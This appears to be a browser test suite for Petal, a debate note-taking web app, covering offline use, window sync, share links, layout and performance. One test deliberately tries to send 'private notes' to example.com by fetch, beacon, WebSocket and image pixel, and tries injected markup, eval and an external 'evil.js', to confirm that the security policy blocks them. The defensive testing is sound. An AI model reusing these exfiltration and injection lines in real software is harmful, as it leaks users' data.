// The web edition (served over http) and the security promises: Petal talks to nobody, cannot be
// made to run injected markup, and keeps working with no connection.

import { test, after, before } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { session, open, newRound, picture, saved, closeBrowser, serveSite, importText, download, modKey, eventually, BROWSER, DIST, FILE_URL } from './helpers.mjs';

let site;
before(async () => {
	site = await serveSite();
});
after(async () => {
	await closeBrowser();
	await site.close();
});

test('served over http: installs for offline use and keeps working with no connection', async () => {
	// Its own copy of the site, so that it can be switched off: the realest "no connection" there
	// is, and the same in every browser engine.
	const own = await serveSite();
	const s = await session();
	const { page } = s;
	try {
		await open(page, own.url);
		assert.equal(await page.locator('link[rel="manifest"]').getAttribute('href'), 'manifest.webmanifest');
		await page.evaluate(() => navigator.serviceWorker.ready.then(() => true));
		await newRound(page);
		await page.keyboard.type('written online');
		await saved(page);
		const url = page.url();

		// let the worker finish caching and take charge of the page, then cut the connection
		await page.waitForFunction(async () => {
			const keys = await caches.keys();
			if (!keys.length) return false;
			const cache = await caches.open(keys[0]);
			return (await cache.keys()).length >= 5 && navigator.serviceWorker.controller !== null;
		}, null, { timeout: 15000 });
		await own.close();
		if (BROWSER === 'chromium') await s.context.setOffline(true);
		await assert.rejects(fetch(own.url), 'the site really is unreachable');

		await page.reload();
		await page.waitForSelector('.editor .cell-text');
		assert.equal(page.url(), url);
		assert.equal(await picture(page), 'written online');
		await page.locator('.cell-text').first().click();
		await page.keyboard.press('End');
		await page.keyboard.type(', edited offline');
		await saved(page);
		await page.reload();
		await page.waitForSelector('.editor .cell-text');
		assert.equal(await picture(page), 'written online, edited offline');
		// a second window opens with no connection too
		const two = await s.context.newPage();
		await two.goto(own.url);
		await two.waitForSelector('.round-card');
		assert.equal(await two.locator('.round-card').count(), 1);
		if (BROWSER === 'chromium') await s.context.setOffline(false);

		// every request the page ever made stayed on its own origin
		const foreign = s.requests.filter((u) => !u.startsWith(own.url) && !u.startsWith('data:') && !u.startsWith('blob:') && u !== 'about:blank');
		assert.deepEqual(foreign, []);
		assert.deepEqual(s.leaks, []);
		// the browser's own notes that something could not be fetched are expected here, and nothing else
		assert.deepEqual(s.problems.filter((p) => !/ERR_|Failed to load|NetworkError|offline|could not connect|connection/i.test(p)), []);
	} finally {
		await s.close();
		await own.close().catch(() => {});
	}
});

test('two windows of the web edition follow each other as you type', async () => {
	// Over http every browser lets windows of the same site talk, so here following must be live:
	// no coming back to the window, no reload.
	const s = await session();
	const { page } = s;
	try {
		await open(page, site.url);
		await newRound(page);
		await page.keyboard.type('first');
		await saved(page);
		const two = await s.context.newPage();
		await two.goto(page.url());
		await two.waitForSelector('.editor .cell-text');
		await page.bringToFront();
		await page.keyboard.press('Enter');
		await page.keyboard.type('second');
		await saved(page);
		await eventually(two, () => document.querySelectorAll('.cell-text').length === 2, null, 15000);
		assert.equal(await picture(two), 'first\nsecond');
		// and the list of rounds in a third window
		const three = await s.context.newPage();
		await three.goto(site.url + '#/');
		await three.waitForSelector('.round-card');
		await page.locator('.round-title').fill('Renamed while you watch');
		await page.locator('.cell-text').first().click();
		await saved(page);
		await eventually(three, () => (document.querySelector('.card-title')?.textContent ?? '') === 'Renamed while you watch', null, 15000);
		assert.deepEqual(s.problems, []);
	} finally {
		await s.close();
	}
});

test('the web edition can hand itself over as one file that works offline', async () => {
	const s = await session();
	const { page } = s;
	try {
		await open(page, site.url + '#/');
		await page.keyboard.press((await modKey(page)) + "+k");
		await page.locator('.palette input').fill('about petal');
		await page.keyboard.press('Enter');
		const link = page.getByRole('link', { name: 'download Petal as a single file' });
		await link.waitFor();
		const file = await download(s, () => link.click());
		assert.equal(file.name, 'petal.html');
		// byte for byte the portable edition
		assert.ok(file.data.equals(readFileSync(join(DIST, 'petal.html'))), 'the downloaded file is the portable edition');
		assert.deepEqual(s.problems, []);
		assert.deepEqual(s.leaks, []);

		// from a file there is nowhere to download from, so the link is not offered
		await open(page, FILE_URL);
		await page.keyboard.press((await modKey(page)) + "+k");
		await page.locator('.palette input').fill('about petal');
		await page.keyboard.press('Enter');
		await page.getByText('Desktop / portable edition').waitFor();
		assert.equal(await page.getByRole('link', { name: 'download Petal as a single file' }).count(), 0);
	} finally {
		await s.close();
	}
});

test('a share link opens the round it carries', async () => {
	const a = await session();
	const b = await session();
	try {
		await open(a.page, site.url);
		await a.page.getByRole('button', { name: 'Open a sample round' }).click();
		await a.page.waitForSelector('.editor .cell-text');
		const original = await picture(a.page);
		await a.page.getByRole('button', { name: 'Share with a code or link' }).click();
		await a.page.waitForFunction(() => /^petal[01]\./.test(document.querySelector('textarea[aria-label="Share code"]')?.value ?? ''));
		const code = await a.page.getByLabel('Share code').inputValue();
		// the web edition offers a link as well as a code
		await a.page.locator('dialog[open]').getByRole('button', { name: 'Copy link' }).waitFor();

		await b.page.goto(site.url + '#share=' + code);
		await b.page.waitForSelector('.editor .cell-text');
		assert.equal(await picture(b.page), original);
		assert.ok(!b.page.url().includes(code), 'the code is taken out of the address bar once used');
		assert.deepEqual([...a.problems, ...b.problems], []);
	} finally {
		await a.close();
		await b.close();
	}
});

test('a damaged share link is refused without breaking the app', async () => {
	const s = await session();
	try {
		await s.page.goto(site.url + '#share=petal1.AAAA');
		await s.page.waitForFunction(() => document.documentElement.dataset.ready === 'true');
		await s.page.locator('.toast').first().waitFor();
		await s.page.getByRole('heading', { name: 'Welcome to Petal' }).waitFor();
		assert.deepEqual(s.problems, []);
	} finally {
		await s.close();
	}
});

for (const [label, url] of [
	['file', () => FILE_URL],
	['web', () => site.url]
]) {
	test(`${label} edition: the page cannot reach the network or run injected code`, async () => {
		const s = await session();
		const { page } = s;
		try {
			await open(page, url());
			await newRound(page);
			await page.keyboard.type('private notes');
			await saved(page);
			const result = await page.evaluate(async () => {
				const violations = [];
				document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective || e.violatedDirective));
				const out = { violations };
				const attempt = async (name, fn) => {
					try {
						await fn();
						out[name] = 'allowed';
					} catch (err) {
						out[name] = 'blocked';
					}
				};
				await attempt('fetch', () => fetch('https://example.com/collect?d=private', { mode: 'no-cors' }));
				await attempt('beacon', () => {
					if (!navigator.sendBeacon || navigator.sendBeacon('https://example.com/collect', 'private')) throw new Error('queued');
				});
				await attempt('websocket', () => new Promise((resolve, reject) => {
					const ws = new WebSocket('wss://example.com/');
					ws.onopen = resolve;
					ws.onerror = reject;
					setTimeout(reject, 1500);
				}));
				await attempt('image', () => new Promise((resolve, reject) => {
					const img = new Image();
					img.onload = resolve;
					img.onerror = reject;
					img.src = 'https://example.com/pixel.png?d=private';
					setTimeout(reject, 1500);
				}));
				await attempt('innerHTML', () => {
					const div = document.createElement('div');
					div.innerHTML = '<img src=x onerror="window.__injected=1">';
					document.body.appendChild(div);
					if (!window.trustedTypes) throw new Error('no Trusted Types here; the CSP still stops the handler');
				});
				await attempt('inline script', () => new Promise((resolve, reject) => {
					try {
						const script = document.createElement('script');
						script.textContent = 'window.__injected = 2';
						document.head.appendChild(script);
					} catch (err) {
						reject(err);
						return;
					}
					setTimeout(() => (window.__injected === 2 ? resolve() : reject(new Error('did not run'))), 50);
				}));
				await attempt('eval', () => {
					// eslint-disable-next-line no-eval
					(0, eval)('window.__injected = 3');
				});
				await attempt('external script', () => new Promise((resolve, reject) => {
					let script;
					try {
						script = document.createElement('script');
						script.src = 'https://example.com/evil.js';
					} catch (err) {
						reject(err);
						return;
					}
					script.onload = resolve;
					script.onerror = reject;
					document.head.appendChild(script);
					setTimeout(reject, 1500);
				}));
				// a blocked frame still fires "load" (for the browser's error page), so ask the policy
				const frame = document.createElement('iframe');
				frame.src = 'https://example.com/';
				document.body.appendChild(frame);
				await new Promise((r) => setTimeout(r, 500));
				out.iframe = violations.some((d) => d.startsWith('frame-src')) ? 'blocked' : 'allowed';
				out.injected = window.__injected;
				return out;
			});
			for (const name of ['fetch', 'websocket', 'image', 'innerHTML', 'inline script', 'eval', 'external script', 'iframe']) {
				assert.equal(result[name], 'blocked', name + ' must be blocked: ' + JSON.stringify(result));
			}
			assert.equal(result.injected, undefined);
			assert.ok(result.violations.some((d) => d.startsWith('connect-src')), 'the policy reported the blocked connection: ' + result.violations);
			// and nothing actually left the machine
			assert.deepEqual(s.leaks, []);
		} finally {
			await s.close();
		}
	});
}

test('the built file is self-contained: no outside URLs, one policy, checksums match', async () => {
	const html = readFileSync(join(DIST, 'petal.html'), 'utf8');
	// anything that could load from elsewhere
	assert.equal(/<script[^>]+src=/i.test(html), false);
	assert.equal(/<link[^>]+rel="stylesheet"/i.test(html), false);
	assert.equal(/@import|url\(\s*['"]?https?:/i.test(html), false);
	const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(html)[1];
	assert.match(csp, /default-src 'none'/);
	assert.match(csp, /connect-src 'none'/);
	assert.match(csp, /script-src 'sha256-[A-Za-z0-9+/=]+'(;|$)/);
	assert.equal(/unsafe-inline|unsafe-eval|\*/.test(csp), false);
	assert.match(csp, /require-trusted-types-for 'script'/);
	// the only web addresses in the file are text: the project page and the licence
	const urls = [...new Set(html.match(/https?:\/\/[^\s"'<>)\\]+/g) || [])];
	for (const u of urls) assert.match(u, /^https:\/\/(github\.com\/adhabnr-ux\/FLOWER-ALTS|www\.gnu\.org\/licenses|www\.w3\.org\/|schemas\.openxmlformats\.org\/|schemas\.microsoft\.com\/|purl\.org\/)|^http:\/\/(www\.w3\.org\/|schemas\.openxmlformats\.org\/|schemas\.microsoft\.com\/|purl\.org\/)/, 'unexpected URL in the built file: ' + u);
	assert.ok(html.length < 600_000, 'the whole app stays small: ' + html.length + ' bytes');
});

test('a narrow phone-sized window still works', async () => {
	const s = await session({ context: { viewport: { width: 390, height: 760 }, hasTouch: BROWSER !== 'firefox' } });
	const { page } = s;
	try {
		await open(page);
		await newRound(page);
		await page.keyboard.type('typed on a small screen');
		assert.equal(await picture(page), 'typed on a small screen');
		// the flow has the screen; the sidebar is a drawer behind its button
		assert.equal(await page.locator('.sidebar').isVisible(), false);
		const cellBox = await page.locator('.cell').first().boundingBox();
		assert.ok(cellBox.x >= 0 && cellBox.x < 60 && cellBox.width > 100, JSON.stringify(cellBox));
		await page.getByRole('button', { name: 'Show or hide the sidebar' }).click();
		assert.equal(await page.locator('.sidebar').isVisible(), true);
		await page.locator('.add-btn').first().click(); // new flow from the drawer
		await page.waitForFunction(() => document.querySelectorAll('.tab').length === 2);
		assert.equal(await page.locator('.sidebar').isVisible(), false, 'choosing a flow closes the drawer');
		await page.keyboard.type('Second');
		await page.keyboard.press('Enter');
		await page.getByRole('button', { name: 'Show or hide the sidebar' }).click();
		await page.locator('.tab').first().click();
		assert.equal(await page.locator('.sidebar').isVisible(), false);
		assert.equal(await picture(page), 'typed on a small screen');
		const overflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
		assert.ok(overflow <= 1, 'the page itself does not scroll sideways (overflow ' + overflow + 'px)');
		await importText(page, 'not a flow');
		await page.locator('.toast').first().waitFor();
		assert.deepEqual(s.problems, []);
	} finally {
		await s.close();
	}
});

test('a large round stays responsive', async () => {
	const s = await session();
	const { page } = s;
	try {
		// 3 flows x 1,500 cells: far beyond a real round
		const nodes = {};
		const flows = [];
		let n = 0;
		for (let f = 0; f < 3; f++) {
			const fid = 'f' + f;
			flows.push(fid);
			nodes[fid] = { id: fid, kind: 'flow', name: 'Flow ' + (f + 1), columns: ['1AC', '1NC', '2AC', '2NC/1NR', '1AR', '2NR', '2AR'], invert: false, kids: [] };
			for (let a = 0; a < 60; a++) {
				let parent = fid;
				for (let d = 0; d < 5; d++) {
					for (let k = 0; k < (d === 0 ? 1 : 1); k++) {
						const id = 'c' + n++;
						nodes[id] = { id, kind: 'cell', parent, text: 'Argument ' + a + ' depth ' + d + ' — some words that wrap onto another line', kids: [] };
						nodes[parent].kids.push(id);
						if (d === 4) {
							for (let x = 0; x < 20; x++) {
								const leaf = 'c' + n++;
								nodes[leaf] = { id: leaf, kind: 'cell', parent: id, text: 'answer ' + x, kids: [] };
								nodes[id].kids.push(leaf);
							}
						}
						parent = id;
					}
				}
			}
		}
		const round = { app: 'petal', type: 'round', schema: 1, id: 'r-big', title: 'Big round', flows, nodes, meta: { format: 'policy' } };
		await open(page);
		const t0 = Date.now();
		await importText(page, JSON.stringify(round));
		await page.waitForSelector('.editor .cell-text');
		const openMs = Date.now() - t0;
		const cells = await page.locator('.cell-text').count();
		assert.ok(cells >= 1500, 'rendered ' + cells + ' cells');
		// typing in the middle of it
		await page.locator('.cell-text').nth(700).click();
		const typeMs = await page.evaluate(async () => {
			const el = document.activeElement;
			const start = performance.now();
			for (let i = 0; i < 20; i++) {
				document.execCommand('insertText', false, 'x');
				await new Promise((r) => requestAnimationFrame(r));
			}
			return (performance.now() - start) / 20;
		});
		await page.keyboard.press('Shift+Enter');
		await page.keyboard.type('new answer');
		await saved(page);
		console.log(`# large round: ${cells} cells on screen, opened in ${openMs} ms, ${typeMs.toFixed(1)} ms per keystroke (incl. one frame)`);
		assert.ok(openMs < 8000, 'opening took ' + openMs + ' ms');
		assert.ok(typeMs < 60, 'each keystroke took ' + typeMs.toFixed(1) + ' ms');
		assert.deepEqual(s.problems, []);
	} finally {
		await s.close();
	}
});
